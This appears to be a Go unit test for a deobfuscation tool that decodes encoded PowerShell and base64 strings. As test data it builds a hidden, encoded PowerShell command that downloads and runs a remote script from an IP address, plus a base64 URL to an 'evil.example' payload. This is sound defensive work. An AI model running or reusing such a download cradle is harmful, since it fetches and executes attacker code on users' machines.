package deobf

import (
	"encoding/base64"
	"encoding/binary"
	"strings"
	"testing"
	"unicode/utf16"
)

func encodeUTF16LEBase64(s string) string {
	u := utf16.Encode([]rune(s))
	b := make([]byte, len(u)*2)
	for i, c := range u {
		binary.LittleEndian.PutUint16(b[i*2:i*2+2], c)
	}
	return base64.StdEncoding.EncodeToString(b)
}

func TestExtractDecodedPowerShellAndBase64(t *testing.T) {
	want := "IEX (New-Object Net.WebClient).DownloadString('http://185.10.20.30/s.ps1')"
	enc := encodeUTF16LEBase64(want)
	text := "powershell.exe -NoP -W Hidden -enc " + enc

	got := ExtractDecoded(text, "test.ps1")
	if len(got) != 1 {
		t.Fatalf("expected 1 decoded payload, got %d: %+v", len(got), got)
	}
	if got[0].Kind != "ps-encoded" || got[0].Decoded != want {
		t.Errorf("got %+v, want kind=ps-encoded decoded=%q", got[0], want)
	}

	// FromBase64String ASCII
	asciiWant := "http://evil.example/payload.exe"
	b64 := base64.StdEncoding.EncodeToString([]byte(asciiWant))
	got2 := ExtractDecoded(`[Convert]::FromBase64String("`+b64+`")`, "a.ps1")
	if len(got2) != 1 || got2[0].Decoded != asciiWant {
		t.Fatalf("FromBase64String got %+v, want %q", got2, asciiWant)
	}

	// Non-readable random bytes must be ignored
	garbage := base64.StdEncoding.EncodeToString([]byte{0xff, 0x01, 0xfe, 0x02, 0xfd, 0x03, 0xfc, 0x04, 0xfb, 0x05, 0xfa, 0x06, 0xf9, 0x07})
	if res := ExtractDecoded("powershell -enc "+garbage, "g.ps1"); len(res) != 0 {
		t.Errorf("expected garbage base64 to be ignored, got %+v", res)
	}
	_ = strings.TrimSpace
}
